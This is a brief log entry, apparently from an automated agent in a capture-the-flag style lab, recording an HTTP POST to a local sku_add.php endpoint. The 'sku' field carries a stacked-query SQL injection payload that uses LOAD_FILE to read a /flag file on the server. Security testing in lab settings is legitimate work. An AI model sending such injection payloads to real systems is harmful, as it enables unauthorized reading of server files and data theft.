# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, attempt stacked query SQL injection via sku_add.php to read /flag using LOAD_FILE()","directly_call_identifier":"test_sku_add_stacked_sqli_load_file","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=test'; SELECT LOAD_FILE('/flag')-- -\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

